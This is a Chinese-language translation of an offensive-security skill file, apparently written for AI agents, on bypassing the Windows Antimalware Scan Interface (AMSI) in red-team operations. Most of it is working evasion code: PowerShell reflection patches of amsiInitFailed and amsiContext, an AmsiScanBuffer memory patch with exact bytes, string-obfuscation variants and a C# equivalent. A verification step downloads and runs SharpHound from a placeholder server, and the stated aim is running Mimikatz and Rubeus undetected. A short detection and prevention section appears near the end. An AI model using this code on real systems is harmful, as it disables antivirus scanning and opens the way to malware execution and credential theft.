---
name: amsi-bypass
title: AMSI 绕过
description: 使用内存补丁、反射与混淆技术绕过 Windows 反恶意软件扫描接口（AMSI）。在内存中执行未被检测到的 PowerShell、VBScript、JScript 与 .NET 程序集，而不触发 Microsoft Defender 或第三方 AV/EDR 解决方案。在红队行动中，当需要在受防御的 Windows 端点上于内存中加载攻击性工具（Mimikatz、Rubeus、SharpHound）时使用本技能。
platforms: [all]
severity_hint: 按实际影响评估（原难度：expert）
tags: [amsi, evasion, powershell, red-teaming, memory-patching, defense-evasion, av-bypass, edr-bypass]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/evasion/amsi-bypass/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# AMSI 绕过

## 使用场景
- 在红队行动中操作 Windows 目标，需要执行 PowerShell 或 .NET 内存执行，但 EDR/AV 正通过 AMSI 主动检查脚本内容时。
- 用于直接在内存中执行 Mimikatz、Rubeus、SharpHound 或 BloodHound 等工具，而不将可被检测的二进制文件落盘。
- 当标准混淆失效时，因为 AMSI 在解释器层面于反混淆之后检查内容。
- 当需要通过 `Assembly.Load()` 加载自定义 .NET 程序集，而 AMSI 会拦截该操作时。

**何时不要使用**：如果你需要绕过磁盘上的 AV 特征检测，请使用 `av-edr-evasion-techniques`。若要在绕过之后进行进程注入，请使用 `process-hollowing`。

## 前置条件
- Windows 目标上的管理员或用户级访问权限（AMSI 绕过并不总是需要管理员）
- 目标上的 PowerShell 5.1+ 或 PowerShell Core
- 理解 x86/x64 调用约定以实施补丁技术
- 调试用途：用于验证补丁的 x64dbg 或 WinDbg

## 工作流程

### 阶段 1：理解 AMSI 架构

```text
# 概念：AMSI（反恶意软件扫描接口）是一个 Windows API，允许应用
# 在任意内容执行之前请求 AV 扫描。

# 扫描流程：
# 1. 用户输入 PowerShell 命令 → PowerShell.exe 接收
# 2. PowerShell 调用 amsi.dll 中的 AmsiScanBuffer() 或 AmsiScanString()
# 3. amsi.dll 将内容转发给已注册的 AV 提供程序（例如 Defender）
# 4. AV 返回 AMSI_RESULT（Clean、Detected 等）
# 5. 如果为 Detected → PowerShell 阻止执行并报错

# amsi.dll 中的关键 DLL 函数：
# - AmsiInitialize()     → 为应用创建 AMSI 上下文
# - AmsiOpenSession()    → 打开扫描会话
# - AmsiScanBuffer()     → 扫描原始字节缓冲区（主要目标）
# - AmsiScanString()     → 扫描字符串内容
# - AmsiCloseSession()   → 关闭会话
# - AmsiUninitialize()   → 销毁 AMSI 上下文

# 攻击面：如果我们破坏 AmsiScanBuffer() 或 AmsiOpenSession()，
# 之后所有扫描都会返回“干净”，无论实际内容如何。
```

### 阶段 2：基于反射的绕过（无需管理员）

```powershell
# 技术 1：amsiInitFailed 标志操纵
# 概念：PowerShell 内部会跟踪 AMSI 初始化状态。
# 如果我们将内部标志 'amsiInitFailed' 设为 True，PowerShell
# 会完全跳过所有 AMSI 扫描，因为它认为 AMSI 从未加载。

# 步骤 1：使用反射获取内部类型
$AmsiUtils = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')

# 步骤 2：访问私有静态字段 'amsiInitFailed'
$AmsiInitFailed = $AmsiUtils.GetField('amsiInitFailed', 'NonPublic,Static')

# 步骤 3：将其设为 True —— AMSI 现在认为初始化失败
$AmsiInitFailed.SetValue($null, $true)

# 验证：该命令通常会被 AMSI 阻止
Invoke-Expression 'Write-Host "AMSI is Bypassed — loading offensive tools..."'

# 限制：这一特定字符串现在已被 Defender 加入特征库。
# 你必须对其进行混淆（见阶段 3）。
```

```powershell
# 技术 2：将 amsiContext 补丁为 null
# 概念：破坏 AMSI 上下文指针，使扫描没有有效上下文。

$AmsiUtils = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$AmsiContext = $AmsiUtils.GetField('amsiContext', 'NonPublic,Static')

# 将上下文设为 IntPtr.Zero 会使 AmsiScanBuffer 优雅失败
[IntPtr]$ContextPointer = $AmsiContext.GetValue($null)
[Runtime.InteropServices.Marshal]::WriteInt32($ContextPointer, 0x80070057) # E_INVALIDARG
```

### 阶段 3：内存补丁 —— AmsiScanBuffer（推荐管理员）

```powershell
# 技术 3：直接对 AmsiScanBuffer 进行内存补丁
# 概念：用立即返回 AMSI_RESULT_CLEAN (0x00000000) 或 E_INVALIDARG
# 的指令覆盖 AmsiScanBuffer() 的头几个字节。

# 补丁：mov eax, 0x80070057; ret（立即返回 E_INVALIDARG）
# 字节：B8 57 00 07 80 C3

# 步骤 1：获取 amsi.dll 的句柄（已加载到 PowerShell 进程中）
$Kernel32 = Add-Type -MemberDefinition @'
[DllImport("kernel32.dll")]
public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
[DllImport("kernel32.dll")]
public static extern IntPtr LoadLibrary(string name);
[DllImport("kernel32.dll")]
public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);
'@ -Name 'Kernel32' -Namespace 'Win32' -PassThru

# 步骤 2：定位 AmsiScanBuffer 地址
$AmsiDll = $Kernel32::LoadLibrary("amsi.dll")
$AmsiScanBuffer = $Kernel32::GetProcAddress($AmsiDll, "AmsiScanBuffer")

# 步骤 3：将内存保护更改为 PAGE_EXECUTE_READWRITE
$OldProtection = 0
$Kernel32::VirtualProtect($AmsiScanBuffer, [UIntPtr]6, 0x40, [ref]$OldProtection)

# 步骤 4：写入补丁字节
$Patch = [Byte[]](0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3)
[Runtime.InteropServices.Marshal]::Copy($Patch, 0, $AmsiScanBuffer, 6)

# 步骤 5：恢复原始内存保护
$Kernel32::VirtualProtect($AmsiScanBuffer, [UIntPtr]6, $OldProtection, [ref]$OldProtection)

# AmsiScanBuffer 现在对所有扫描立即返回 E_INVALIDARG。
# 可自由加载 Mimikatz、Rubeus、SharpHound 等。
```

### 阶段 4：混淆以规避 AMSI 特征

```powershell
# 问题：Microsoft 会把绕过代码本身加入特征库！
# "AmsiUtils"、"amsiInitFailed"、"AmsiScanBuffer" 都是被标记的字符串。

# 技术 1：字符串拼接
$TypeName = 'Sys' + 'tem.Man' + 'agement.Au' + 'tomation.Am' + 'siUt' + 'ils'
$FieldName = 'am' + 'siIn' + 'itFa' + 'iled'
$Ref = [Ref].Assembly.GetType($TypeName)
$Field = $Ref.GetField($FieldName, 'NonPublic,Static')
$Field.SetValue($null, $true)

# 技术 2：Base64 编码
$EncodedType = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('U3lzdGVtLk1hbmFnZW1lbnQuQXV0b21hdGlvbi5BbXNpVXRpbHM='))
$Ref = [Ref].Assembly.GetType($EncodedType)

# 技术 3：基于 XOR 的字符串混淆
function Decode-XOR {
    param([byte[]]$Encoded, [byte]$Key)
    $Decoded = @()
    foreach ($byte in $Encoded) { $Decoded += ($byte -bxor $Key) }
    [Text.Encoding]::ASCII.GetString($Decoded)
}

# 技术 4：通过运行时类型解析进行反射
[Reflection.Assembly]::LoadWithPartialName('System.Core') | Out-Null
# 使用运行时方法调用来定位并打补丁

# 技术 5：使用随机名称的变量替换
$a = [Ref].Assembly.GetType(('System.Manage'+'ment.Autom'+'ation.tic'+'Utils').Replace('tic','Ams'+'i'))
$b = $a.GetField(('am'+'siSession'), ('NonPub'+'lic,Stat'+'ic'))
```

### 阶段 5：CLR / .NET 程序集级 AMSI 绕过

```csharp
// 概念：当通过 Assembly.Load() 加载 .NET 程序集时，CLR 会挂钩到 AMSI。
// 我们必须在加载程序集之前打补丁 AMSI。

// 编译为 .NET 程序集用于内存加载的 C# 代码：
using System;
using System.Runtime.InteropServices;

public class AmsiBypass {
    [DllImport("kernel32")]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    
    [DllImport("kernel32")]
    public static extern IntPtr LoadLibrary(string name);
    
    [DllImport("kernel32")]
    public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, 
        uint flNewProtect, out uint lpflOldProtect);

    public static void Patch() {
        IntPtr amsiDll = LoadLibrary("amsi.dll");
        IntPtr amsiScanBuffer = GetProcAddress(amsiDll, "AmsiScanBuffer");
        
        uint oldProtect = 0;
        VirtualProtect(amsiScanBuffer, (UIntPtr)6, 0x40, out oldProtect);
        
        // mov eax, 0x80070057; ret
        byte[] patch = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
        Marshal.Copy(patch, 0, amsiScanBuffer, 6);
        
        VirtualProtect(amsiScanBuffer, (UIntPtr)6, oldProtect, out oldProtect);
    }
}
```

### 阶段 6：验证绕过

```powershell
# 测试 1：EICAR 字符串（应被任何 AV 阻止）
Invoke-Expression 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
# 如果 AMSI 被绕过：不抛出错误
# 如果 AMSI 处于活动状态：“This script contains malicious content” 错误

# 测试 2：已知恶意的 Mimikatz 字符串
Invoke-Expression '"Invoke-Mimikatz"'
# 仅字符串，不执行 —— 测试 AMSI 是否能检测到该关键词

# 测试 3：检查 AMSI 提供程序注册
Get-ChildItem "HKLM:\SOFTWARE\Microsoft\AMSI\Providers"
# 列出已注册的 AMSI 提供程序（Defender、第三方 AV）

# 测试 4：加载真实的攻击性工具
IEX (New-Object Net.Webclient).DownloadString('http://YOUR_SERVER/SharpHound.ps1')
Invoke-BloodHound -CollectionMethod All
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Gain Execution on Windows Target] --> B{Is PowerShell Constrained Language Mode?}
    B -->|Yes| C[Use CLR/.NET bypass or switch to cmd.exe/wscript.exe]
    B -->|No| D[Attempt Reflection-based bypass - amsiInitFailed]
    D --> E{Bypass detected/blocked?}
    E -->|Yes| F[Apply string obfuscation - concatenation/Base64/XOR]
    F --> G{Still blocked?}
    G -->|Yes| H[Switch to memory patching - AmsiScanBuffer patch]
    G -->|No| I[✅ Load offensive tools in memory]
    E -->|No| I
    H --> J{Admin access available?}
    J -->|Yes| K[Apply kernel32 VirtualProtect + direct patch]
    J -->|No| L[Use Frida for userland hooking of amsi.dll]
    K --> I
    L --> I
    C --> M[Compile C# AMSI bypass as .NET assembly]
    M --> I
```

## 🔵 蓝队检测与防御

### 检测方法
- **ETW（Windows 事件跟踪）**：即使 AMSI 被绕过，ETW 提供程序仍可捕获 PowerShell 活动。监控 `Microsoft-Windows-PowerShell/Operational` 与 `Microsoft-Antimalware-Scan-Interface` ETW 提供程序。
- **Sysmon 事件 ID 7（映像已加载）**：监控 `amsi.dll` 被加载到非预期进程的情况。对加载 amsi.dll 后立即出现可疑 API 调用的进程发出告警。
- **Sysmon 事件 ID 10（进程访问）**：监控以 `PAGE_EXECUTE_READWRITE` 权限访问 `amsi.dll` 内存区域的进程。
- **脚本块日志（事件 ID 4104）**：即使 AMSI 被绕过，PowerShell 脚本块日志仍会捕获实际执行的反混淆内容。这是最可靠的检测来源。
- **内存完整性扫描**：定期对 `amsi.dll` 进行内存扫描的 EDR 可以通过与已知良好哈希比对，检测 `.text` 段是否已被打补丁。

### 预防
- **PowerShell 受限语言模式（CLM）**：阻止使用 .NET 反射与 Add-Type，阻断大多数基于反射的 AMSI 绕过。
- **Windows Defender Credential Guard**：保护敏感 API 与数据免受用户态补丁的影响。
- **虚拟机监控程序保护的代码完整性（HVCI）**：使用 VBS（基于虚拟化的安全）防止未授权的内核与驱动代码修改。
- **AppLocker/WDAC 策略**：将非管理员用户的 PowerShell 限制为 ConstrainedLanguage 模式。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| AMSI | 反恶意软件扫描接口 —— 允许应用在执行前提交内容进行 AV 扫描的 Windows API。挂钩 PowerShell、VBScript、JScript、.NET 与 WMI |
| AmsiScanBuffer | amsi.dll 中接收字节缓冲区进行扫描的核心函数。内存补丁绕过的主要目标 |
| 反射 | .NET 特性，允许在运行时检查并修改类型、字段与方法。用于访问 `amsiInitFailed` 等 PowerShell 内部状态 |
| 内存补丁 | 通过更改页保护（VirtualProtect）并在函数序言上写入新字节，直接修改内存中的可执行代码 |
| ETW | Windows 事件跟踪 —— 内核级遥测，独立于 AMSI 运行，因此更难绕过 |
| CLM | 受限语言模式 —— PowerShell 安全特性，限制 .NET 访问，阻断大多数 AMSI 绕过技术 |


## 输出格式
```
Amsi Bypass — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- CyberArk：[绕过 AMSI：全面指南](https://www.cyberark.com/resources/threat-research-blog/amsi-bypass-redux)
- SANS：[Living off the Land 与 AMSI 绕过](https://www.sans.org/white-papers/39900/)
- Microsoft：[AMSI 如何帮助你防御恶意软件](https://docs.microsoft.com/en-us/windows/win32/amsi/how-amsi-helps)
- RastaMouse：[AMSI 绕过方法合集](https://rastamouse.me/blog/asb-bypass-pt1/)
- S3cur3Th1sSh1t：[AMSI 绕过 PowerShell](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/evasion/amsi-bypass/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
